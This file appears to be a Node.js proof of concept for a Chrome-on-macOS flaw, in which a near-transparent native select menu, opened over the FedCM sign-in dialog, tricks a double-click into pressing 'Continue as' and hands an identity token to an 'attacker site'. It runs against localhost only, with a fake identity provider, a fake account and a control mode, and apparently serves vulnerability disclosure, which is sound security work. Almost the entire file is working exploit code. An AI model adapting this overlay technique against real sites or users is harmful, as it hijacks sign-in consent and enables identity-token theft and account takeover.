// Chrome on macOS: a native <select> menu covers the FedCM dialog, the second click of a double-click lands on "Continue as".
// Run: node fedcm-select-poc.mjs            control without the menu: node fedcm-select-poc.mjs control
// Other build: CHROME=/path/to/Chromium node fedcm-select-poc.mjs
// Fake identity provider and fake account, localhost only, temporary browser profile, no feature flags.
import {spawn} from 'child_process'; import http from 'http'; import fs from 'fs'; import os from 'os';
const mode = process.argv[2], I = 'http://localhost:18490', A = 'http://127.0.0.1:18490', z = t => new Promise(r => setTimeout(r, t));
const page = `<!doctype html><meta charset=utf-8><title>attacker site</title><style>body{font:18px system-ui;margin:0}
#b{position:fixed;right:10px;top:135px;width:380px;height:44px;font-size:22px}select{position:fixed;right:0;top:0;width:425px;height:40px;opacity:.01;font-size:32px}#o{padding:60px 20px;white-space:pre-wrap;width:50vw}</style>
<select id=s></select><button id=b>1. Click here</button><div id=o></div><script>
const t0 = performance.now(), ev = window.events = [], L = x => { ev.push(Math.round(performance.now() - t0) + ' ms  ' + x); o.textContent = ev.join('\\n'); fetch('/log?' + encodeURIComponent(ev.at(-1))); };
const sp = n => '\\u00a0'.repeat(n);
for (let i = 0; i < 9; i++) s.add(new Option(i == 3 ? sp(5) + "2. Double-click here" + sp(16) : sp(52)));
s.selectedIndex = 0; const control = /control/.test(location.search);
b.onclick = () => {
  b.remove(); L('FedCM requested');
  navigator.credentials.get({identity: {context: 'continue', providers: [{configURL: '${I}/config.json', clientId: 'lab', nonce: '1'}]}, mediation: 'required'})
    .then(c => L('TOKEN RECEIVED BY ATTACKER: ' + c.token), e => L(e.name + ' ' + e.message));
  // Open the menu on blur (the dialog takes focus, seen on 159) or after t ms, whichever comes first.
  const q = new URLSearchParams(location.search); let done = 0;
  const pick = why => { if (done++) return; try { s.showPicker(); L('menu opened, ' + why + ', focus=' + document.hasFocus()); } catch (e) { L('showPicker ' + e.name + ' ' + e.message); } };
  if (!control) { addEventListener('blur', () => { L('blur'); setTimeout(pick, +(q.get('d') ?? 0), 'blur'); }, {once: true}); setTimeout(pick, +(q.get('t') ?? 300), 'timer'); }
};
s.onchange = () => L('first click hit the menu'); s.onclick = () => L('select click');
</script>`;
const h = (q, r) => {
  const u = new URL(q.url, I), p = u.pathname, j = o => { r.setHeader('Content-Type', 'application/json'); r.end(JSON.stringify(o)); };
  r.setHeader('Access-Control-Allow-Origin', q.headers.origin || '*'); r.setHeader('Access-Control-Allow-Credentials', 'true');
  if (p == '/log') { if (u.search.includes('first')) globalThis.hit = Date.now(); console.log('  page:', decodeURIComponent(u.search.slice(1))); return r.end(); }
  if (p == '/login') { r.setHeader('Set-Login', 'logged-in'); r.setHeader('Content-Type', 'text/html'); return r.end(`<title>fake IdP</title>signed in<script>navigator.login.setStatus("logged-in"); setTimeout(() => location = '${A}/' + location.search, 600)</script>`); }
  if (p == '/.well-known/web-identity') return j({provider_urls: [I + '/config.json']});
  if (p == '/config.json') return j({accounts_endpoint: '/accounts', client_metadata_endpoint: '/meta', id_assertion_endpoint: '/token', login_url: '/login'});
  if (p == '/accounts') return j({accounts: [{id: '1', name: 'Lab User', given_name: 'Lab', email: 'lab@example.test', approved_clients: []}]});
  if (p == '/meta') return j({privacy_policy_url: A + '/p', terms_of_service_url: A + '/t'});
  if (p == '/token') { console.log('  IdP: token requested ' + (Date.now() - (globalThis.hit || Date.now())) + ' ms after the menu click'); q.resume(); return q.on('end', () => j({token: 'LAB-IDENTITY-TOKEN'})); }
  r.setHeader('Content-Type', 'text/html'); r.end(page);
};
http.createServer(h).listen(18490, '127.0.0.1'); http.createServer(h).listen(18490, '::1');
const prof = fs.mkdtempSync(os.tmpdir() + '/fedcm-poc-');
const c = spawn(process.env.CHROME || '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', ['--user-data-dir=' + prof, '--no-first-run', '--no-default-browser-check', '--use-mock-keychain', '--window-size=1200,831', I + '/login' + (mode == 'control' ? '?control' : '?d=' + (process.env.D ?? 0) + '&t=' + (process.env.T ?? 100))], {stdio: ['ignore', 'ignore', 'pipe']});
const end = async () => { c.kill(); await z(1200); fs.rmSync(prof, {recursive: true, force: true}); process.exit(0); };
process.on('SIGINT', end); process.on('SIGTERM', end); c.on('exit', end); c.stderr.resume(); console.log('Click 1, then double-click the row. Close Chrome or press Ctrl+C to stop.');
